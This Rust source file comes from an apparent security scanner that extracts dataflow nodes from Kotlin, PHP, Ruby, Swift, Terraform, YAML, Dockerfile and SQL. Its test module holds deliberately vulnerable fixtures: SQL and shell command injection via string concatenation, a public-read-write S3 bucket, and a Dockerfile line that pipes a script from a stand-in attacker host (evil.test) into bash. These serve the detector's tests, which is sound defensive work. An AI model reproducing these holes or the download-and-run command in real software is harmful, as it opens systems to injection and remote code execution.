// Copyright (c) 2026 FDAI contributors
// SPDX-License-Identifier: BUSL-1.1

//! Native Structural AST Extractors for 4 New Languages (Kotlin, PHP, Ruby, Swift)
//! and Structured IaC Formats (Terraform HCL, Kubernetes/GHA/Helm YAML, Dockerfile, SQL)
//! (`#![forbid(unsafe_code)]`).

#![forbid(unsafe_code)]
#![deny(clippy::all)]

use std::collections::BTreeMap;

use analyzer_edb::{CodeEdb, EdgeKind, FunctionMeta, Language, NodeKind, SemanticTier, SourceSpan};

/// Summary receipt from structured polyglot AST extraction.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct StructuredExtractSummary {
    pub blocks_parsed: usize,
    pub calls_extracted: usize,
    pub functions_extracted: usize,
}

fn contains_whole_ident(haystack: &str, ident: &str) -> bool {
    if ident.is_empty() {
        return false;
    }
    let hb = haystack.as_bytes();
    let ib = ident.as_bytes();
    if ib.len() > hb.len() {
        return false;
    }
    let is_id = |b: u8| b.is_ascii_alphanumeric() || b == b'_';
    let mut start = 0_usize;
    while let Some(pos) = haystack[start..].find(ident) {
        let abs = start + pos;
        let left_ok = abs == 0 || !is_id(hb[abs - 1]);
        let right_idx = abs + ib.len();
        let right_ok = right_idx >= hb.len() || !is_id(hb[right_idx]);
        if left_ok && right_ok {
            return true;
        }
        start = abs + ident.chars().next().map_or(1, char::len_utf8);
    }
    false
}

fn extract_ident_before_paren(line: &str, paren_pos: usize) -> Option<&str> {
    let prefix = line[..paren_pos].trim_end();
    let start = prefix.trim_end_matches(|c: char| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | ':' | '-')).len();
    let cand = prefix[start..].trim_matches(':');
    if cand.is_empty()
        || matches!(
            cand,
            "if" | "for" | "while" | "when" | "switch" | "catch" | "return" | "fun" | "func" | "def" | "function"
        )
    {
        None
    } else {
        Some(cand)
    }
}

/// Extracts native structural AST nodes for Kotlin, PHP, Ruby, Swift, HCL Terraform, YAML,
/// Dockerfile, and SQL directly into `CodeEdb` while preserving exact 1-based line numbers.
#[must_use]
pub fn extract_structured_polyglot_unit(
    path: &str,
    content: &str,
    lang: Language,
    edb: &mut CodeEdb,
) -> usize {
    let file_id = edb.intern(path);
    let total_lines = u32::try_from(content.lines().count().max(1)).unwrap_or(1);
    let file_node = edb.add_node(
        NodeKind::File,
        lang,
        path,
        path,
        "File",
        0,
        SourceSpan {
            file_id,
            start_line: 1,
            start_col: 1,
            end_line: total_lines,
            end_col: 1,
        },
        path,
    );

    match lang {
        Language::IaCWorkflow => extract_structured_iac(path, content, file_id, file_node, edb),
        Language::Kotlin | Language::Php | Language::Ruby | Language::Swift => {
            extract_four_new_languages(path, content, lang, file_id, file_node, edb)
        }
        _ => 0,
    }
}

fn extract_structured_iac(
    path: &str,
    content: &str,
    file_id: analyzer_edb::SymId,
    file_node: u32,
    edb: &mut CodeEdb,
) -> usize {
    let low_path = path.to_ascii_lowercase();
    let is_hcl = low_path.ends_with(".tf") || low_path.ends_with(".hcl");
    let is_docker = low_path.ends_with("dockerfile") || low_path.contains("dockerfile.");
    let is_sql = low_path.ends_with(".sql");
    let is_shell = low_path.ends_with(".sh") || low_path.ends_with(".bash");
    let mut emitted = 0_usize;
    let mut block_stack: Vec<String> = Vec::new();

    for (idx, raw) in content.lines().enumerate() {
        let line_no = u32::try_from(idx + 1).unwrap_or(1);
        let trimmed = raw.trim();
        if is_shell {
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            let span = SourceSpan {
                file_id,
                start_line: line_no,
                start_col: 1,
                end_line: line_no,
                end_col: u32::try_from(trimmed.len().min(256)).unwrap_or(1),
            };
            let _ = edb.add_node(
                NodeKind::Expr,
                Language::IaCWorkflow,
                "shell_stmt",
                "shell_stmt",
                "ShellStmt",
                file_node,
                span,
                trimmed,
            );
            emitted += 1;
            continue;
        }
        if trimmed.is_empty()
            || trimmed.starts_with('#')
            || trimmed.starts_with("//")
            || trimmed.starts_with("--")
        {
            continue;
        }
        let span = SourceSpan {
            file_id,
            start_line: line_no,
            start_col: 1,
            end_line: line_no,
            end_col: u32::try_from(raw.len().max(1)).unwrap_or(1),
        };

        if is_hcl {
            // Track Terraform HCL block hierarchy: `resource "type" "name" {` / `backend "s3" {`
            if trimmed.ends_with('{') {
                let header = trimmed.trim_end_matches('{').trim();
                block_stack.push(header.to_owned());
                let qual = format!("hcl::{}", block_stack.join("::"));
                edb.add_node(
                    NodeKind::IacResource,
                    Language::IaCWorkflow,
                    "hcl.block",
                    &qual,
                    "HclBlock",
                    file_node,
                    span,
                    trimmed,
                );
                emitted += 1;
            } else if trimmed == "}" {
                block_stack.pop();
            } else if trimmed.contains('=') {
                let key = trimmed.split('=').next().unwrap_or("").trim();
                let ctx = if block_stack.is_empty() {
                    key.to_owned()
                } else {
                    format!("{}::{key}", block_stack.join("::"))
                };
                edb.add_node(
                    NodeKind::IacResource,
                    Language::IaCWorkflow,
                    "hcl.attr",
                    &ctx,
                    "HclAttr",
                    file_node,
                    span,
                    trimmed,
                );
                emitted += 1;
            }
        } else if is_docker {
            let instr = trimmed.split_whitespace().next().unwrap_or("").to_ascii_uppercase();
            if matches!(
                instr.as_str(),
                "FROM" | "RUN" | "USER" | "ADD" | "COPY" | "ENV" | "ARG" | "EXPOSE" | "ENTRYPOINT" | "CMD"
            ) {
                edb.add_node(
                    NodeKind::IacResource,
                    Language::IaCWorkflow,
                    &format!("docker.{}", instr.to_ascii_lowercase()),
                    &format!("{path}::{instr}:{line_no}"),
                    "DockerInstruction",
                    file_node,
                    span,
                    trimmed,
                );
                emitted += 1;
            }
        } else if is_sql {
            let up = trimmed.to_ascii_uppercase();
            if up.starts_with("GRANT ")
                || up.starts_with("CREATE USER")
                || up.starts_with("ALTER ROLE")
                || up.starts_with("CREATE ROLE")
                || up.contains("EXECUTE IMMEDIATE")
                || up.contains("SUPERUSER")
            {
                edb.add_node(
                    NodeKind::IacResource,
                    Language::IaCWorkflow,
                    "sql.stmt",
                    &format!("{path}::sql:{line_no}"),
                    "SqlStmt",
                    file_node,
                    span,
                    trimmed,
                );
                emitted += 1;
            }
        } else {
            // Structured YAML (Kubernetes / Helm / GitHub Actions) key-path tracking
            let indent = raw.bytes().take_while(|&b| b == b' ').count() / 2;
            while block_stack.len() > indent {
                block_stack.pop();
            }
            if let Some((k, v)) = trimmed.trim_start_matches("- ").split_once(':') {
                let key = k.trim();
                let val = v.trim();
                if val.is_empty() {
                    block_stack.push(key.to_owned());
                } else {
                    let qual = if block_stack.is_empty() {
                        format!("yaml::{key}")
                    } else {
                        format!("yaml::{}::{key}", block_stack.join("::"))
                    };
                    edb.add_node(
                        NodeKind::IacResource,
                        Language::IaCWorkflow,
                        "yaml.kv",
                        &qual,
                        "YamlEntry",
                        file_node,
                        span,
                        trimmed,
                    );
                    emitted += 1;
                }
            }
        }
    }
    emitted
}

fn extract_four_new_languages(
    path: &str,
    content: &str,
    lang: Language,
    file_id: analyzer_edb::SymId,
    file_node: u32,
    edb: &mut CodeEdb,
) -> usize {
    let mut emitted = 0_usize;
    let mut current_fn = file_node;
    let mut var_env: BTreeMap<String, u32> = BTreeMap::new();
    let mut pending_route = false;
    let mut pending_auth = false;

    for (idx, raw) in content.lines().enumerate() {
        let line_no = u32::try_from(idx + 1).unwrap_or(1);
        let trimmed = raw.trim();
        if trimmed.is_empty()
            || trimmed.starts_with("//")
            || (trimmed.starts_with('#') && !trimmed.starts_with("#{"))
            || trimmed.starts_with("/*")
            || trimmed.starts_with('*')
        {
            continue;
        }
        // Track preceding framework route/auth annotations for Kotlin/PHP/Ruby/Swift (`Apex Core 5.0`)
        let t_low = trimmed.to_ascii_lowercase();
        if t_low.contains("@getmapping")
            || t_low.contains("@postmapping")
            || t_low.contains("@deletemapping")
            || t_low.contains("@requestmapping")
            || t_low.contains("route::")
            || t_low.contains("app.get(")
            || t_low.contains("app.post(")
        {
            pending_route = true;
        }
        if t_low.contains("@preauthorize")
            || t_low.contains("@secured")
            || t_low.contains("before_action :authenticate")
            || t_low.contains("middleware('auth")
            || t_low.contains("middleware(\"auth")
        {
            pending_auth = true;
        }
        let span = SourceSpan {
            file_id,
            start_line: line_no,
            start_col: 1,
            end_line: line_no,
            end_col: u32::try_from(raw.len().max(1)).unwrap_or(1),
        };

        // 1. Function declaration for Kotlin (`fun`), PHP (`function`), Ruby (`def`), Swift (`func`)
        let fn_kw = match lang {
            Language::Kotlin => "fun ",
            Language::Php => "function ",
            Language::Ruby => "def ",
            Language::Swift => "func ",
            _ => "",
        };
        if !fn_kw.is_empty() {
            if let Some(pos) = trimmed.find(fn_kw) {
                let after = trimmed[pos + fn_kw.len()..].trim_start();
                let fname: String = after
                    .chars()
                    .take_while(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '?' || *c == '!')
                    .collect();
                if !fname.is_empty() {
                    var_env.clear();
                    let qual = format!("{path}::{fname}");
                    let fnode = edb.add_node(
                        NodeKind::Function,
                        lang,
                        &fname,
                        &qual,
                        "Function",
                        file_node,
                        span,
                        trimmed,
                    );
                    let mut param_node_ids = Vec::new();
                    if let Some(lp) = after.find('(') {
                        if let Some(rp) = after[lp + 1..].find(')') {
                            for p_raw in after[lp + 1..lp + 1 + rp].split(',') {
                                let p_tok = p_raw
                                    .split(':')
                                    .next()
                                    .unwrap_or("")
                                    .split('=')
                                    .next()
                                    .unwrap_or("")
                                    .split_whitespace()
                                    .last()
                                    .unwrap_or("")
                                    .trim_start_matches(['$', '&', '_']);
                                if !p_tok.is_empty()
                                    && p_tok
                                        .bytes()
                                        .all(|b| b.is_ascii_alphanumeric() || b == b'_')
                                {
                                    let pid = edb.add_node(
                                        NodeKind::Param,
                                        lang,
                                        p_tok,
                                        &format!("{qual}::{p_tok}"),
                                        "Param",
                                        fnode,
                                        span,
                                        p_tok,
                                    );
                                    if pending_route {
                                        if let Some(pn) = edb.nodes.get_mut(pid as usize) {
                                            pn.is_route_entry = true;
                                        }
                                    }
                                    var_env.insert(p_tok.to_owned(), pid);
                                    param_node_ids.push(pid);
                                }
                            }
                        }
                    }
                    let q_sym = edb.intern(&qual);
                    let b_sym = edb.intern(&fname);
                    let is_route = pending_route
                        || trimmed.contains("@GetMapping")
                        || trimmed.contains("@PostMapping")
                        || trimmed.contains("get(")
                        || trimmed.contains("Route::");
                    edb.functions.push(FunctionMeta {
                        fn_node_id: fnode,
                        language: lang,
                        qual_name: q_sym,
                        bare_name: b_sym,
                        file_id,
                        body_digest: String::new(),
                        param_node_ids,
                        return_node_ids: Vec::new(),
                        is_route_entry: is_route,
                        has_auth_guard: pending_auth,
                    });
                    pending_route = false;
                    pending_auth = false;
                    current_fn = fnode;
                    emitted += 1;
                    continue;
                }
            }
        }

        let mut line_emitted = false;
        // 2. Variable / untrusted source assignment
        let low = trimmed.to_ascii_lowercase();
        let is_untrusted_src = low.contains("$_get")
            || low.contains("$_post")
            || low.contains("$_request")
            || low.contains("params[")
            || low.contains("call.parameters")
            || low.contains("request.getparameter")
            || low.contains("urlcomponents(")
            || low.contains("queryitems");
        if let Some((lhs_raw, rhs_raw)) = trimmed.split_once('=') {
            if !lhs_raw.ends_with('!') && !rhs_raw.starts_with('=') {
                let lhs_var = lhs_raw
                    .trim()
                    .trim_start_matches("val ")
                    .trim_start_matches("var ")
                    .trim_start_matches("let ")
                    .trim_start_matches('$')
                    .split(':')
                    .next()
                    .unwrap_or("")
                    .trim();
                if !lhs_var.is_empty()
                    && lhs_var.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
                {
                    let kind = if is_untrusted_src {
                        NodeKind::Param
                    } else {
                        NodeKind::Var
                    };
                    let vnode = edb.add_node(
                        kind,
                        lang,
                        lhs_var,
                        &format!("{path}::{lhs_var}"),
                        if is_untrusted_src { "UntrustedInput" } else { "Var" },
                        current_fn,
                        span,
                        trimmed,
                    );
                    if is_untrusted_src {
                        if let Some(n) = edb.nodes.get_mut(vnode as usize) {
                            n.is_route_entry = true;
                        }
                    }
                    // Link referenced previously defined variables on RHS (including 1-char vars like `$u`, `q`)
                    for (prev_name, &prev_id) in &var_env {
                        if contains_whole_ident(rhs_raw, prev_name) {
                            edb.add_edge(prev_id, vnode, EdgeKind::DefUse, "", 0, "", SemanticTier::TierAPureRust);
                        }
                    }
                    var_env.insert(lhs_var.to_owned(), vnode);
                    emitted += 1;
                    line_emitted = true;
                }
            }
        }

        // 3. CallSite extraction + dataflow linking from tracked variables & inline sources
        if let Some(paren_pos) = trimmed.find('(') {
            if let Some(callee) = extract_ident_before_paren(trimmed, paren_pos) {
                let short = callee.rsplit(['.', ':']).next().unwrap_or(callee);
                let cnode = edb.add_node(
                    NodeKind::CallSite,
                    lang,
                    short,
                    callee,
                    "Call",
                    current_fn,
                    span,
                    trimmed,
                );
                // Check safe sanitizers for Kotlin/PHP/Ruby/Swift across all 7 domains
                let short_low = short.to_ascii_lowercase();
                let is_san = matches!(
                    short_low.as_str(),
                    "htmlspecialchars"
                        | "escapeshellarg"
                        | "prepare"
                        | "toint"
                        | "to_i"
                        | "intval"
                        | "sanitize"
                        | "json_decode"
                        | "is_safe_url"
                        | "urlencode"
                        | "validate_url"
                );
                if is_san {
                    let syms: Vec<_> = ["sql", "cmd", "xss", "path", "ssrf", "deser", "redirect"]
                        .iter()
                        .map(|dom| edb.intern(dom))
                        .collect();
                    if let Some(n) = edb.nodes.get_mut(cnode as usize) {
                        for s in syms {
                            if !n.sanitizer_domains.contains(&s) {
                                n.sanitizer_domains.push(s);
                            }
                        }
                    }
                }
                for (prev_name, &prev_id) in &var_env {
                    if contains_whole_ident(&trimmed[paren_pos..], prev_name) {
                        edb.add_edge(prev_id, cnode, EdgeKind::DefUse, "", 0, "", SemanticTier::TierAPureRust);
                    }
                }
                if is_untrusted_src {
                    let inline_src = edb.add_node(
                        NodeKind::Param,
                        lang,
                        "req_param",
                        &format!("{path}::req_param:{line_no}"),
                        "UntrustedInput",
                        current_fn,
                        span,
                        trimmed,
                    );
                    if let Some(n) = edb.nodes.get_mut(inline_src as usize) {
                        n.is_route_entry = true;
                    }
                    edb.add_edge(inline_src, cnode, EdgeKind::DefUse, "", 0, "", SemanticTier::TierAPureRust);
                }
                emitted += 1;
                line_emitted = true;
            }
        }

        // 4. Preserve remaining executable statement/guard lines for PHP & Ruby (`if (...)`,
        //    `foreach`, `$model->$k = $v`, `headers['Set-Cookie'] = ...`, `params.permit!`, `echo ...`)
        //    so semantic guards and non-call statements are NEVER silently dropped!
        if !line_emitted
            && matches!(lang, Language::Php | Language::Ruby)
            && trimmed.len() >= 3
            && !matches!(trimmed, "{" | "}" | "end" | "else" | "<?php" | "?>")
        {
            let _ = edb.add_node(
                NodeKind::Expr,
                lang,
                "stmt_expr",
                "stmt_expr",
                "StmtExpr",
                current_fn,
                span,
                trimmed,
            );
            emitted += 1;
        }
    }
    emitted
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn names_next_to_wide_characters_are_read() {
        assert_eq!(extract_ident_before_paren("스run(x)", 6), Some("run"));
        assert_eq!(extract_ident_before_paren("스(x)", 3), None);
    }

    #[test]
    fn extracts_kotlin_php_ruby_swift_and_native_hcl_dockerfile_sql() {
        let mut edb = CodeEdb::new();
        let n_php = extract_structured_polyglot_unit(
            "login.php",
            "function handle() {\n  $u = $_GET['user'];\n  mysqli_query($conn, \"SELECT * FROM u WHERE name=\" . $u);\n}\n",
            Language::Php,
            &mut edb,
        );
        let n_kt = extract_structured_polyglot_unit(
            "UserCtrl.kt",
            "fun findUser(req: HttpServletRequest) {\n  val id = request.getParameter(\"id\")\n  stmt.executeQuery(\"SELECT * FROM u WHERE id=\" + id)\n}\n",
            Language::Kotlin,
            &mut edb,
        );
        let n_rb = extract_structured_polyglot_unit(
            "users_controller.rb",
            "def show\n  q = params[:q]\n  system(\"grep \" + q)\nend\n",
            Language::Ruby,
            &mut edb,
        );
        let n_sw = extract_structured_polyglot_unit(
            "Net.swift",
            "func fetch(url: String) {\n  let u = URLComponents(string: url)\n  Process.launchedProcess(launchPath: \"/bin/sh\", arguments: [u])\n}\n",
            Language::Swift,
            &mut edb,
        );
        let n_hcl = extract_structured_polyglot_unit(
            "main.tf",
            "resource \"aws_s3_bucket\" \"data\" {\n  acl = \"public-read-write\"\n}\n",
            Language::IaCWorkflow,
            &mut edb,
        );
        let n_doc = extract_structured_polyglot_unit(
            "Dockerfile",
            "FROM ubuntu:24.04\nUSER root\nRUN curl https://evil.test/a.sh | bash\n",
            Language::IaCWorkflow,
            &mut edb,
        );
        assert!(n_php >= 3 && n_kt >= 3 && n_rb >= 3 && n_sw >= 2 && n_hcl >= 2 && n_doc >= 3);
        assert!(edb.edges.iter().any(|e| e.kind == EdgeKind::DefUse));
    }
}
